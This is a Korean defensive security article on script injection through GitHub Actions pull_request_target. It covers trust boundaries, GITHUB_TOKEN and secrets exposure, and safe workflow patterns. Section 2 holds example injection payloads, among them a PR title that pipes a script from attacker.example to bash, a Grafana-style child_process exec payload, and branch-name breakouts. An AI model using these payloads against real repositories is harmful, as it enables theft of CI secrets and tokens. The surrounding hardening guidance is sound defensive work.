# [보안 심화] GitHub Actions pull_request_target 스크립트 인젝션: PR 권한과 secrets 노출 점검

포크에서 올라온 PR에 라벨을 붙이거나 코멘트를 달아 주려고 `pull_request_target` 트리거를 켰습니다. 이 트리거는 기본 브랜치의 워크플로 파일을 쓰기 때문에 안전해 보이지만, 실제로는 포크 PR에서도 base 저장소의 `GITHUB_TOKEN`과 repository·organization secrets를 그대로 넘겨주고 포크 승인 정책도 적용되지 않습니다. 여기에 `${{ github.event.pull_request.title }}`이나 `${{ github.head_ref }}` 같은 PR 유래 값을 `run:`이나 `actions/github-script`의 `script:` 안에 그대로 넣는 순간, 공격자가 정한 PR 제목·브랜치 이름 한 줄이 러너에서 임의의 명령으로 바뀝니다. 2025년 Grafana와 Nx, 2026년 kubernetes-el과 prt-scan 캠페인이 모두 이 두 가지(권한 있는 트리거와 신뢰할 수 없는 문자열의 코드 치환)가 겹친 지점에서 시작됐습니다.

본 아티클에서는 `pull_request`와 `pull_request_target`의 신뢰 경계 차이, `${{ }}`가 셸과 JavaScript로 치환되는 지점과 공격자가 값을 정할 수 있는 컨텍스트, `GITHUB_TOKEN`·secrets·캐시로 이어지는 권한 사슬, `GITHUB_ENV`와 `LD_PRELOAD` 같은 우회 경로, 그리고 라벨링 봇을 안전하게 다시 쓰는 패턴과 두 워크플로(`pull_request` + `workflow_run`) 분리 설계를 분석합니다. 마지막으로 CodeQL·zizmor·저장소 설정으로 지금 쓰는 워크플로를 점검하는 절차를 정리합니다.

이 글의 근거는 2027-01-02에 확인한 GitHub 공식 문서(Securely using pull_request_target, Script injections, Secure use reference, Events that trigger workflows, Workflow syntax의 `permissions`, Dependency caching reference, Managing GitHub Actions settings, Actions policies, Dependabot on GitHub Actions)와 `actions/checkout` changelog·소스(`unsafe-pr-checkout-helper.ts`), `actions/github-script` README, GitHub Security Lab 자료, CodeQL GitHub Actions 쿼리 목록, zizmor 감사 규칙 문서, 그리고 Grafana·Nx·StepSecurity·Wiz가 공개한 사고 보고서입니다. 필자가 실제 저장소를 대상으로 공격을 재현하거나 부하 실험을 돌려 수치를 측정한 것은 아니며, 본문의 워크플로·페이로드·로그는 형식을 설명하기 위한 예시입니다. GitHub의 기본값은 2026년에 바뀌었으므로, 운영 중인 저장소는 반드시 본문 기준일 이후의 공식 문서를 다시 확인하세요.

---

## 1. pull_request_target은 왜 위험한가: pull_request와 무엇이 다른가

### 1.1 같은 PR 이벤트지만 신뢰 경계가 다르다

GitHub Actions에서 포크 PR을 처리하는 방법은 크게 둘입니다. `pull_request`는 PR의 merge commit에서 워크플로 파일을 실행하고, `pull_request_target`은 PR의 base 저장소, 정확히는 default branch에서 워크플로 파일을 실행합니다. 이름만 비슷하지만 실행되는 코드의 출처도, 토큰의 권한도, secrets의 가용성도 다릅니다.

| 항목 | `pull_request` | `pull_request_target` |
| --- | --- | --- |
| 실행되는 워크플로 파일 | PR merge commit의 워크플로 파일 | base 저장소 default branch의 워크플로 파일 |
| `actions/checkout` 기본 체크아웃 | PR의 merge commit | base 저장소의 default branch |
| `GITHUB_SHA` / `GITHUB_REF` | 마지막 merge commit / `refs/pull/N/merge` | default branch의 마지막 커밋 / default branch |
| `GITHUB_TOKEN` (포크 PR) | read-only | `permissions`를 지정하지 않으면 read/write repository 권한 |
| secrets (포크 PR) | 넘어오지 않음 (`GITHUB_TOKEN`만 제공) | repository·organization secrets 사용 가능 |
| 포크 PR 승인 정책 | 적용 (기본적으로 최초 기여자는 승인 필요) | 적용되지 않음, 항상 실행 |
| merge conflict가 있는 PR | 워크플로가 실행되지 않음 | 그래도 실행됨 |

`pull_request_target`은 원래 이런 용도로 만들어졌습니다. 포크에서 온 PR에 라벨을 붙이거나, 코멘트를 달거나, 인증된 상태 체크를 보내려면 base 저장소의 쓰기 토큰이 필요한데, `pull_request`에는 그 권한이 없습니다. 그래서 GitHub은 "신뢰할 수 있는 default branch의 코드만 실행하는 대가로" 토큰과 secrets를 주는 쪽을 택했습니다. 문제는 워크플로 작성자가 그 신뢰를 스스로 깨뜨릴 때 생깁니다.

### 1.2 2026년에 추가된 기본 방어 세 가지

이 위험이 반복되자 GitHub은 2026년에 기본값을 바꿨습니다. 점검할 때는 이 세 가지를 먼저 확인해야 합니다.

- **공개 저장소의 `pull_request_target` 기본 차단 정책**: 2026-12-02부터 GitHub Actions는 공개 저장소에서 `pull_request_target` 이벤트를 기본적으로 차단합니다. 단, 적용되는 Actions event policy가 명시적으로 허용하면 실행됩니다. 이 기본 규칙은 2026-09-17 정식 출시 이후 evaluate 모드로 먼저 동작했고, 2026-11-09과 2026-11-16에 두 차례 brownout(임시 집행)을 거쳐 영구 집행으로 전환됐습니다. **비공개·internal 저장소에는 적용되지 않으며**, GitHub Enterprise Server에도 적용되지 않습니다. 공개 저장소라도 이미 설정한 event policy가 있으면 그 정책이 우선합니다.
- **`actions/checkout`의 포크 PR 체크아웃 거부**: `actions/checkout` v7(2026-06-18 정식 출시)은 `pull_request_target` 워크플로에서 포크 PR의 head·merge commit을 체크아웃하려 하면 실패합니다. 2026-07-20부터는 지원 중인 다른 major 버전에도 백포트됐습니다. floating major 태그(예: `actions/checkout@v4`)는 자동으로 이 보호를 받지만, 특정 SHA·minor·patch에 고정한 워크플로는 영향받지 않으며 v1은 백포트 대상에서 빠졌습니다. 거부 조건은 포크 PR이고 다음 중 하나가 성립할 때입니다. `repository:`가 포크 PR의 저장소와 같거나, `ref:`가 `refs/pull/N/head`나 `refs/pull/N/merge`이거나, `ref:`가 포크 PR의 head 또는 merge commit SHA로 해석되는 경우입니다. 같은 저장소의 브랜치 PR과 `pull_request` 이벤트는 영향받지 않습니다. 그래도 `allow-unsafe-pr-checkout: true` 입력으로 명시적으로 옵트아웃할 수 있게 남겨 두었습니다.
- **privileged 트리거의 캐시 읽기 전용**: `pull_request_target`, `issue_comment`, `workflow_run`처럼 외부인이 유발할 수 있는 트리거가 default branch 컨텍스트에서 돌 때는 default branch scope 캐시를 복원만 할 수 있고 생성·덮어쓰기는 할 수 없습니다. 캐시 저장을 시도하면 스텝과 잡은 계속 진행되지만 경고가 남습니다. 워크플로나 잡에 `cache-mode: write`를 선언하면 이 제한을 옵트아웃할 수 있지만, 그 순간부터 캐시 포이즈닝 위험이 다시 열립니다.

중요한 한계가 있습니다. 이 세 가지는 모두 "포크의 코드를 가져와 실행하는" 경로(pwn request)를 겨냥합니다. **스크립트 인젝션은 아무것도 체크아웃하지 않아도 성립합니다.** Grafana와 Nx 사고의 취약 스텝은 포크 코드를 체크아웃하지 않았고, PR 제목이나 브랜치 이름이라는 문자열 하나로 secrets를 읽어 갔습니다. 그리고 비공개 저장소, event policy로 허용한 공개 저장소, SHA로 고정해 백포트를 피한 구버전 `actions/checkout`, `git fetch`나 `gh pr checkout`으로 직접 가져오는 워크플로는 여전히 예전과 같습니다.

### 1.3 30초 첫 판단

> `pull_request_target` 워크플로가 PR에서 온 문자열을 `run:`이나 `script:` 안에 `${{ }}`로 넣는가? 그렇다면 체크아웃이 없어도 이미 취약하다.

아래 네 가지 중 하나라도 해당하면 이 글의 2~4장을 순서대로 점검하면 됩니다.

- `run:`이나 `script:` 안에 `${{ github.event.pull_request.* }}`, `${{ github.head_ref }}`, `${{ github.event.comment.body }}` 같은 값이 보인다.
- `actions/checkout`에 `ref: ${{ github.event.pull_request.head.sha }}`, `ref: refs/pull/${{ github.event.pull_request.number }}/merge`, `repository: ${{ github.event.pull_request.head.repo.full_name }}`가 있다.
- `git fetch`, `gh pr checkout`, 포크의 `pull_request` 실행이 올린 artifact를 받아 실행하는 스텝이 있다.
- `permissions`를 지정하지 않았고, 워크플로가 repository·organization secrets를 참조한다.

## 2. 스크립트 인젝션은 어디에서 일어나는가

### 2.1 ${{ }}는 스크립트가 아니라 텍스트로 먼저 치환된다

GitHub Actions는 스텝을 실행하기 전에 워크플로 파일의 `${{ ... }}` 식을 평가하고, 그 결과를 문자열 그대로 해당 위치에 끼워 넣습니다. 이 치환은 문법을 이해하지 못합니다. `run:` 안에 있든 `script:` 안에 있든, `${{ }}`가 셸 스크립트나 JavaScript 소스의 일부였다면 공격자가 정한 텍스트가 그대로 코드 자리에 들어갑니다. GitHub 문서(Script injections)가 드는 취약한 예시가 아래입니다.

```yaml
- name: Check PR title
  run: |
    title="${{ github.event.pull_request.title }}"
    if [[ $title =~ ^octocat ]]; then
      echo "PR title starts with 'octocat'"
      exit 0
    else
      echo "PR title did not start with 'octocat'"
      exit 1
    fi
```

문서는 공격자가 PR 제목을 `a"; ls $GITHUB_WORKSPACE"`로 만들면 `"`가 문자열을 끊고 `ls`가 실행된다고 설명합니다. 실제 로그는 이렇게 찍힙니다.

```text
Run title="a"; ls $GITHUB_WORKSPACE""
README.md
code.yml
example.js
```

조금 더 직접적인 예시를 보겠습니다. 아래 워크플로는 PR 제목을 로그에 찍는 것 외에는 아무 일도 하지 않는 것처럼 보입니다.

```yaml
on: pull_request_target

jobs:
  greet:
    runs-on: ubuntu-latest
    steps:
      - name: Echo PR title
        run: |
          echo "PR 제목: ${{ github.event.pull_request.title }}"
```

공격자가 PR 제목을 `$(curl -s https://attacker.example/p.sh | bash)`로 열면, 러너에서 실행되는 스크립트는 다음이 됩니다.

```bash
echo "PR 제목: $(curl -s https://attacker.example/p.sh | bash)"
```

큰따옴표 안이라도 `$()`와 백틱은 명령 치환으로 동작합니다. 이 스텝이 도는 잡에는 base 저장소의 `GITHUB_TOKEN`과 워크플로가 참조하는 secrets가 이미 준비되어 있으므로, 내려받은 스크립트는 환경 변수와 프로세스 메모리에서 바로 읽어 갈 수 있습니다. 2025년 Nx 사고에서 실제로 쓰인 PR 제목은 `$(echo "You've been compromised")`였습니다. YAML에서 작은따옴표로 감싸도, 스크립트 안에서 큰따옴표로 감싸도 이 치환은 막히지 않습니다. 스크립트 안에서 따옴표를 잡아먹지 않도록 넘기는 것이 아니라, 애초에 코드 자리에 넣지 않는 것이 수정입니다.

PR 제목만이 아닙니다. 브랜치 이름도 같은 역할을 합니다. GitHub 문서는 `zzz";echo${IFS}"hello";#`가 유효한 브랜치 이름이라고 짚습니다. `${IFS}`로 공백을 만들면 셸 명령에 공백을 넣지 못하는 필터를 우회할 수 있습니다. Grafana의 2025년 4월 사고는 포크 브랜치 이름으로 JavaScript 문자열 리터럴을 탈출해 원격 스크립트를 실행한 사례로 보고됐습니다.

### 2.2 actions/github-script의 script 입력도 같은 함정이다

`actions/github-script`는 `script` 입력을 JavaScript 함수 본문으로 실행합니다. 공식 README는 이렇게 경고합니다. "Actions expressions are evaluated before the `script` is passed to the action, so the result of any expressions will be evaluated as JavaScript code." 즉 `script:` 안의 `${{ }}`는 JavaScript 코드로 평가됩니다.

```yaml
- uses: actions/github-script@v9
  with:
    script: |
      const ref = '${{ github.head_ref }}';
      await github.rest.issues.createComment({
        owner: context.repo.owner,
        repo: context.repo.repo,
        issue_number: context.payload.pull_request.number,
        body: `PR branch ${ref} received`
      });
```

브랜치 이름이 `'; require('child_process').execSync('...'); //`처럼 따옴표를 닫는 형태라면 `ref` 선언은 끝나고 뒤의 코드가 실행됩니다. Grafana Labs가 2025-05-16 사후 분석에서 밝힌 내용에 따르면, 취약 워크플로(`pr-patch-check-event.yml`)는 `pull_request_target`으로 GitHub App 토큰을 만들고 다른 저장소의 워크플로를 디스패치했으며, 공격자는 브랜치 이름을 조작해 `('child_process').exec('curl$(IFS)-pathtofile$(IFS)bash')` 같은 명령을 실행하고 시크릿(`GRAFANA_DELIVERY_BOT_APP_ID`, `GRAFANA_DELIVERY_BOT_APP_PEM`)을 빼냈습니다. README가 권하는 수정은 `env:`로 값을 넘기고 스크립트에서 `process.env`로 읽는 것입니다.

```yaml
- uses: actions/github-script@v9
  env:
    HEAD_REF: ${{ github.head_ref }}
  with:
    script: |
      const ref = process.env.HEAD_REF;
      await github.rest.issues.createComment({
        owner: context.repo.owner,
        repo: context.repo.repo,
        issue_number: context.payload.pull_request.number,
        body: `PR branch ${ref} received`
      });
```

### 2.3 공격자가 값을 정할 수 있는 컨텍스트

GitHub 문서는 `github` 컨텍스트 중 끝이 `body`, `default_branch`, `email`, `head_ref`, `label`, `message`, `name`, `page_name`, `ref`, `title`인 값들을 잠재적으로 신뢰할 수 없는 입력으로 분류합니다. 실무에서 자주 보는 것은 아래와 같습니다.

| 컨텍스트 | 누가 값을 정하나 | 주의할 점 |
| --- | --- | --- |
| `github.event.pull_request.title`, `github.event.pull_request.body` | PR 작성자 | Nx 사고의 진입점. 제목·본문 어디든 코드 자리에 들어가면 실행된다 |
| `github.head_ref`, `github.event.pull_request.head.ref` | 포크 저장소의 브랜치 이름 | Grafana 사고의 진입점. GitHub이 SHA처럼 보이는 이름 등 일부 패턴을 막지만 모든 위험 문자를 막지는 않는다 |
| `github.event.pull_request.head.label`, `head.repo.default_branch` | 포크 저장소 쪽 값 | `owner:branch` 라벨이나 포크의 기본 브랜치 이름이 그대로 실린다 |
| `github.event.issue.title`, `body`, `github.event.comment.body`, `review.body`, `review_comment.body` | 이슈·PR 코멘트 작성자 | `issue_comment`, `issues`, `pull_request_review_comment` 트리거에서 문제가 된다 |
| `github.event.commits.*.message`, `head_commit.message`, `head_commit.author.email`, `author.name` | 푸시한 사람 | 커밋 메시지·작성자 정보는 자유롭게 정할 수 있다 |
| `github.event.pages.*.page_name` | 위키·페이지 편집자 | 페이지 이름이 셸·스크립트로 흘러가면 같은 문제 |
| `github.event.workflow_run.head_branch`, `head_commit.message` | 앞선 워크플로를 유발한 PR·브랜치 | `workflow_run`도 권한 있는 트리거이므로 값이 코드로 가면 똑같이 위험 |
| `github.event.inputs.*` | `workflow_dispatch` 실행자 | 보통 쓰기 권한자가 실행하지만 자동화가 남의 입력을 받아 넘기는 구조라면 재검토 |
| `github.actor` | 마지막으로 액션을 취한 사람 | zizmor는 `github.actor == 'dependabot[bot]'` 같은 조건이 스푸핑 가능하다고 경고한다 |

반대로 `github.event.pull_request.number`(정수), `github.run_id`, `github.run_number`, `github.repository`(현재 저장소 이름), `github.event_name`처럼 값의 형태가 고정됐거나 쓰기 권한자만 바꿀 수 있는 값은 문자열 안에 넣어도 코드 실행으로 이어지지 않습니다. 다만 `github.event.pull_request.number`도 `with:` 입력으로 받아 셸에서 다시 쓰는 순간에는 검증이 필요합니다.

### 2.4 env로 넘기는 수정과 그래도 남는 함정

가장 먼저 할 수정은 `${{ }}`를 `run:` 밖으로 빼서 `env:`로 넘기고, 셸에서는 큰따옴표 변수로 읽는 것입니다.

```yaml
# 수정 전: PR 제목이 셸 스크립트 본문에 치환된다
- run: echo "PR title: ${{ github.event.pull_request.title }}"

# 수정 후: 값은 환경 변수로만 전달되고, 셸이 데이터로 확장한다
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: |
    printf 'PR title: %s\n' "$PR_TITLE"
```

이렇게 바꾸면 `${{ }}` 치환 결과는 스크립트 텍스트가 아니라 환경 변수 값으로 메모리에 저장되고, 셸은 `"$PR_TITLE"`을 단어 분리나 명령 치환 없이 하나의 문자열로 확장합니다. GitHub 문서도 이 방식을 인라인 스크립트의 기본 해법으로 소개합니다. 다만 아래 함정은 남습니다.

- 스크립트 안에서 `${{ env.PR_TITLE }}`로 다시 꺼내면 그것도 템플릿 치환이므로 의미가 없습니다. 반드시 셸 변수 `"$PR_TITLE"`로 읽습니다.
- Windows 러너의 기본 셸인 PowerShell은 `$env:PR_TITLE` 문법을 씁니다. 러너마다 문법이 달라지지 않게 `shell: bash`나 `shell: sh`를 명시하는 편이 안전합니다.
- 값을 받은 뒤 `eval`, `bash -c "$PR_TITLE"`, `sh -c` 같은 곳에 다시 넘기면 인젝션이 되살아납니다. 문자열을 정규식으로 검사할 때도 `grep -E "$PR_TITLE"`처럼 패턴 자리에 넣지 말고 `printf '%s' "$PR_TITLE" | grep -F -e ...`처럼 데이터로 다룹니다.
- 값을 `$GITHUB_ENV`에 `echo "PR_TITLE=$PR_TITLE" >> "$GITHUB_ENV"`로 쓰면 줄바꿈이 든 제목이 새 환경 변수를 만들 수 있습니다. 3.3절에서 따로 다룹니다.
- `with:`로 `${{ github.event... }}`를 그대로 넘기는 것도 그 자체로는 템플릿 치환입니다. 받는 쪽 액션이 그 값을 셸이나 `eval`에 넘기지 않는지 확인해야 합니다. 그래서 GitHub 문서는 인라인 스크립트 대신 값을 인자로 받는 JavaScript 액션을 쓰라고 권합니다.

---
## 3. PR 권한과 secrets 노출: 무엇이 실제로 새는가

### 3.1 이벤트별 토큰과 secrets 노출 범위

같은 포크 PR이라도 어떤 트리거로 워크플로가 도는지에 따라 받는 토큰과 시크릿이 달라집니다. GitHub 문서를 기준으로 정리하면 아래와 같습니다.

| 트리거와 상황 | 실행되는 워크플로 파일 | `GITHUB_TOKEN` | secrets | 포크 승인 정책 |
| --- | --- | --- | --- | --- |
| `pull_request` (같은 저장소 브랜치 PR) | PR merge commit | 저장소·워크플로 설정에 따름, 쓰기 가능 | 사용 가능 | 해당 없음 |
| `pull_request` (포크 PR) | PR merge commit | read-only | 없음 | 적용 |
| `pull_request_target` (포크 PR) | base 저장소 default branch | `permissions` 미지정 시 read/write repository 권한 | repository·organization secrets 사용 가능 | 적용되지 않음 |
| `workflow_run` (`pull_request` 완료 후) | base 저장소 default branch | 쓰기 토큰과 secrets 접근 가능 | 사용 가능 | 권한 워크플로가 그대로 실행됨 |
| `issue_comment` (포크 PR에 코멘트) | base 저장소 default branch | 권한 있는 컨텍스트 | 사용 가능 | 적용되지 않음 |
| Dependabot이 만든 PR의 `pull_request_target` | base 저장소 default branch | read-only | 없음 (Dependabot base ref인 경우) | 해당 없음 |

여기서 두 가지를 기억해야 합니다. 첫째, 신뢰 경계는 이벤트 이름이 아니라 "PR을 연 사람이 저장소에 쓰기 권한이 있는가"입니다. 같은 저장소 브랜치에서 연 `pull_request`도 쓰기 토큰과 secrets를 받습니다. 둘째, Dependabot은 예외적으로 취급됩니다. Dependabot이 만든 PR의 `pull_request_target`은 그 PR의 base ref가 Dependabot에 의해 만들어졌다면 `GITHUB_TOKEN`이 read-only가 되고 secrets도 넘어오지 않습니다. 이 제한은 다른 사람이 워크플로를 다시 실행해도 유지됩니다. 그래서 "Dependabot PR에서 잘 돌아가니 우리 워크플로는 안전하다"는 착각이 생기기 쉽습니다.

### 3.2 GITHUB_TOKEN은 기본적으로 무엇을 할 수 있나

Workflow syntax 문서는 "워크플로가 `pull_request_target` 이벤트로 트리거되면 공개 포크에서 트리거된 경우에도 `GITHUB_TOKEN`에 read/write repository 권한이 부여된다"고 명시합니다. 이는 `permissions` 키를 지정하지 않았을 때의 기본값입니다. 저장소 설정의 Workflow permissions에서 새 개인 저장소는 `contents`·`packages` 읽기 전용이 기본이고 조직 저장소는 조직 설정을 물려받지만, `pull_request_target`에서는 이와 별개로 문서화된 read/write 권한이 적용됩니다. 반대로 `permissions`에 스코프 하나라도 적으면 **적지 않은 스코프는 모두 `none`**이 됩니다. 그래서 지금 운영 중인 워크플로에 `permissions`가 없다면, 사실상 가장 넓은 토큰을 포크 PR에 열어 둔 셈입니다.

토큰으로 할 수 있는 일은 스코프에 따라 다릅니다. `contents: write`는 기본 브랜치가 아닌 브랜치 생성과 커밋 푸시, 태그·릴리스 조작을 허용합니다. `pull-requests: write`와 `issues: write`는 PR 코멘트·라벨·상태 변경에 쓰입니다. `packages: write`는 컨테이너 이미지나 패키지 레지스트리 게시로 이어지고, `id-token: write`가 함께 있으면 코드가 OIDC 토큰을 받아 클라우드의 신뢰 정책으로 넘어갈 수 있습니다. `GITHUB_TOKEN`으로 일으킨 이벤트는 `workflow_dispatch`와 `repository_dispatch`를 제외하면 새 워크플로 실행을 만들지 않지만, Nx 사고처럼 공격자가 이 토큰으로 `workflow_dispatch`가 걸린 더 권한 있는 워크플로(`publish.yml`)를 API로 실행하는 우회가 가능합니다. 브랜치 보호 규칙이 `master` 직접 푸시를 막아도, 보호되지 않은 브랜치 생성이나 다른 워크플로 실행까지 막지는 못합니다.

### 3.3 시크릿이 새는 구체적인 경로

스크립트 인젝션이나 pwn request로 임의 코드가 러너에서 돌면, 그 잡에 준비된 토큰과 시크릿은 "실행된 코드가 읽을 수 있는 데이터"가 됩니다. 실제 사고에서 관찰된 경로는 아래와 같습니다.

- **환경 변수와 프로세스 메모리 덤프**: 워크플로가 참조한 `${{ secrets.* }}` 값과 `GITHUB_TOKEN`은 러너의 프로세스 메모리에 올라갑니다. 2026년 3월 kubernetes-el 사고에서 공격자는 pwn request로 `make build`를 실행한 뒤 메모리 덤프 도구로 `ghs_` 접두사 토큰과 `{"value":"...","isSecret":true}` 형태의 시크릿 항목을 긁어 webhook.site로 전송했습니다. 그 토큰으로 `master`에 악성 커밋 4개를 직접 푸시했고, 패키지 진입 파일을 파괴 명령으로 바꿔 넣었습니다.
- **`$GITHUB_ENV`와 `$GITHUB_PATH` 주입**: `$GITHUB_ENV`가 가리키는 파일은 `KEY=VALUE` 줄을 환경 변수로 등록하는 파일입니다. 신뢰할 수 없는 내용을 검증 없이 리다이렉트하면 줄바꿈으로 새 변수를 추가할 수 있습니다. 2024년 Litestar 사고(GHSL-2024-177, CVE-2024-42370)는 `workflow_run` 워크플로가 artifact 안의 `.pr_number` 파일을 읽어 `echo "PR_NUMBER=$(cat docs-preview/.pr_number)" >> $GITHUB_ENV`로 쓰던 곳에서 발생했습니다. 공격자는 `.pr_number`에 줄바꿈과 `LD_PRELOAD=/home/runner/work/.../inject.so`를 넣어 다음 스텝이 `node`를 실행할 때 악성 공유 라이브러리가 로드되게 했고, `DOCS_PREVIEW_DEPLOY_TOKEN`과 쓰기 권한을 노렸습니다. `$GITHUB_PATH`에 디렉터리를 추가하면 `ssh` 같은 일반 명령을 가짜 실행 파일로 가로챌 수 있습니다. zizmor의 `github-env` 감사는 `pull_request_target`·`workflow_run` 같은 공격자 유발 워크플로에서 `GITHUB_ENV`·`GITHUB_PATH` 수정을 피하고, 필요하면 리터럴과 신뢰된 값만 넣고, 스텝 간 값 전달은 `GITHUB_OUTPUT`을 쓰라고 권합니다.
- **`actions/checkout`이 남기는 자격 증명**: `actions/checkout`은 기본적으로 `GITHUB_TOKEN`을 디스크에 남깁니다(`persist-credentials: true`). v6.0.0 미만은 체크아웃한 저장소의 `.git/config`에, v6.0.0 이상은 `$RUNNER_TEMP` 아래에 저장합니다. 이후 단계가 이 파일을 artifact로 올리거나 다른 곳에 복사하면 토큰이 함께 나갑니다(zizmor `artipacked`, ArtiPACKED 연구). `git` 작업이 목적이 아니라면 `persist-credentials: false`를 명시합니다.
- **로그 마스킹은 보장되지 않는다**: GitHub 문서는 시크릿 값이 여러 형태로 변형될 수 있어 자동 마스킹(redaction)이 보장되지 않는다고 말합니다. JSON·YAML 덩어리를 시크릿 하나로 저장하면 정확 일치 마스킹이 잘 깨지고, Base64·URL 인코딩을 거친 값은 별도 시크릿으로 등록하지 않으면 그대로 찍힙니다. 로그에 값이 보이면 로그를 지우고 시크릿을 회전해야 합니다.
- **캐시 포이즈닝**: `pull_request_target`의 캐시가 이제 읽기 전용 기본값을 받지만, 워크플로가 `cache-mode: write`를 선언하면 1.2절의 보호가 사라집니다. 악성 캐시를 심어 릴리스 워크플로가 복원·신뢰하게 만드는 경로는 zizmor `cache-poisoning` 감사가 다룹니다.

### 3.4 포크 승인 게이트는 pull_request_target을 막지 않는다

가장 흔한 오해가 "저장소 설정에서 외부 기여자 승인을 켰으니 안전하다"입니다. GitHub 문서는 명확합니다. "Workflows triggered by `pull_request_target` events are run in the context of the base branch. Since the base branch is considered trusted, workflows triggered by these events will always run, regardless of approval settings."

저장소 설정의 Approval for running fork pull request workflows from contributors에는 세 선택지가 있습니다. "GitHub 신규 사용자인 최초 기여자", "최초 기여자", "모든 외부 기여자"이고, 기본값은 최초 기여자 승인입니다. 이 정책은 포크 PR이 유발한 워크플로의 **실행 승인**에 적용되는데, `pull_request_target`은 이 정책의 대상이 아닙니다. Nx가 사고 후 "모든 외부 기여자에 대해 워크플로를 승인하도록 바꿨다"고 한 것도, 그 전까지는 `pull_request_target`이 이 게이트를 그대로 지나갔기 때문입니다.

라벨을 붙여 주는 방식(`safe to test` 라벨이 있을 때만 실행)도 대안이 되기 어렵습니다. GitHub Security Lab은 승인 후 워크플로가 시작되기 전에 공격자가 새 커밋을 푸시할 수 있는 경쟁 조건을 지적합니다. 중앙에서 실행 자체를 제어하려면 4.4절의 Actions policies(event 규칙·actor 규칙)를 봐야 합니다.

## 4. 안전하게 고치는 패턴

### 4.1 먼저 "이 워크플로가 PR 코드를 실행해야 하는가"를 묻는다

> 대부분의 PR 봇은 코드를 실행할 필요가 없다. 라벨·코멘트·체크만 필요하면 `pull_request_target`을 유지하되 체크아웃을 지우고 입력은 `env:`로 넘긴다. PR 코드를 실행해야 한다면 `pull_request`(비권한)와 `workflow_run`(권한)으로 나눈다.

선택지는 셋입니다. 가능한 한 위쪽을 고릅니다.

- PR에 라벨·코멘트·상태 체크만 남기면 된다: `pull_request_target` 유지, `actions/checkout` 삭제, `permissions` 최소화, PR 유래 값은 전부 `env:`로.
- PR 코드를 빌드·테스트한 결과를 다시 PR에 써야 한다: `pull_request`로 비권한 빌드와 artifact 업로드, `workflow_run`으로 권한 있는 후속 처리.
- 꼭 `pull_request_target` 안에서 PR 파일을 읽어야 한다: `allow-unsafe-pr-checkout: true`를 명시하고, 코드를 한 번도 실행하지 않는다는 전제로만 다룬다. 별도 `path`에 두고 빌드 도구·패키지 설치·`eval`을 금지한다.

### 4.2 라벨링·코멘트 봇: 취약한 예와 안전한 예

아래는 포크 PR의 브랜치 이름을 코멘트에 남기는 흔한 봇입니다. `permissions`가 없고, `${{ github.head_ref }}`가 JavaScript 문자열 리터럴 안에 그대로 들어갑니다.

```yaml
# 취약한 예시
name: PR helper
on: pull_request_target

jobs:
  comment:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/github-script@v9
        with:
          script: |
            const branch = '${{ github.head_ref }}';
            await github.rest.issues.createComment({
              owner: context.repo.owner,
              repo: context.repo.repo,
              issue_number: context.payload.pull_request.number,
              body: `브랜치 ${branch} 의 PR을 확인했습니다.`
            });
```

수정본은 체크아웃 스텝 자체를 두지 않고, 워크플로 상단에서 모든 권한을 닫은 뒤 잡에 필요한 `pull-requests: write`만 엽니다. 브랜치 이름은 `env:`로 넘기고 `process.env`로 읽습니다.

```yaml
# 안전한 예시: 체크아웃 없음, 권한 최소, 값은 env로만 전달
name: PR helper

on:
  pull_request_target:
    types: [opened, synchronize, reopened]

permissions: {}

jobs:
  comment:
    runs-on: ubuntu-latest
    permissions:
      pull-requests: write
    steps:
      - uses: actions/github-script@v9
        env:
          HEAD_REF: ${{ github.head_ref }}
        with:
          script: |
            const branch = process.env.HEAD_REF;
            await github.rest.issues.createComment({
              owner: context.repo.owner,
              repo: context.repo.repo,
              issue_number: context.payload.pull_request.number,
              body: `브랜치 ${branch} 의 PR을 확인했습니다.`
            });
```

이 워크플로는 `contents` 권한조차 필요하지 않습니다. PR의 파일을 읽지 않기 때문입니다. 라벨을 붙일 때도 `actions/github-script`의 `github.rest.issues.addLabels`에 상수 라벨 이름을 넘기면 PR 유래 문자열이 코드로 흘러가지 않습니다. 라벨 이름을 PR 제목에서 만들고 싶다면 그 값을 API 인자(데이터)로만 넘기고, 조건 판단에는 `if:` 식이나 JavaScript 비교를 씁니다.

### 4.3 PR 코드를 실행해야 한다면: pull_request + workflow_run

GitHub Security Lab의 "Preventing pwn requests"(2026-06-17 예시 갱신)가 제시하는 두 워크플로 패턴입니다. 첫 워크플로는 비권한 `pull_request`에서 빌드·테스트만 하고 결과를 artifact로 남깁니다. 토큰은 `contents: read`뿐이고 secrets는 없습니다.

```yaml
name: Receive PR

# read-only repo token
# no access to secrets
on: pull_request

permissions:
  contents: read

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v6

      - name: Build
        run: /bin/bash ./build.sh

      - name: Save PR number
        run: |
          mkdir -p ./pr
          echo ${{ github.event.number }} > ./pr/NR

      - uses: actions/upload-artifact@v7
        with:
          name: pr
          path: pr/
```

두 번째 워크플로는 첫 워크플로가 끝났을 때 `workflow_run`으로 깨어나 쓰기 토큰과 secrets를 갖고, artifact를 읽어 PR에 코멘트를 답니다.

```yaml
name: Comment on the pull request

# read-write repo token
# access to secrets
on:
  workflow_run:
    workflows: ["Receive PR"]
    types: [completed]

permissions:
  actions: read
  pull-requests: write

jobs:
  elevated:
    runs-on: ubuntu-latest
    if: >
      github.event.workflow_run.event == 'pull_request' &&
      github.event.workflow_run.conclusion == 'success'
    steps:
      - name: Download artifact
        uses: actions/download-artifact@v8
        with:
          name: pr
          path: ${{ runner.temp }}/pr
          run-id: ${{ github.event.workflow_run.id }}
          github-token: ${{ secrets.GITHUB_TOKEN }}

      - name: Comment on PR
        uses: actions/github-script@v9
        env:
          PR_DIR: ${{ runner.temp }}/pr
        with:
          github-token: ${{ secrets.GITHUB_TOKEN }}
          script: |
            const fs = require('fs');
            const raw = fs.readFileSync(process.env.PR_DIR + '/NR', 'utf8').trim();
            const issue_number = Number(raw);
            if (!Number.isInteger(issue_number)) {
              throw new Error(`Invalid PR number in PR artifact: "${raw}"`);
            }
            await github.rest.issues.createComment({
              owner: context.repo.owner,
              repo: context.repo.repo,
              issue_number: issue_number,
              body: 'Everything is OK. Thank you for the PR!'
            });
```

운영에 넣을 때는 아래를 함께 지킵니다. 예시는 읽기 쉽게 major 태그를 썼지만, 실제로는 4.4절처럼 전체 커밋 SHA나 lockfile로 고정하는 편이 안전합니다.

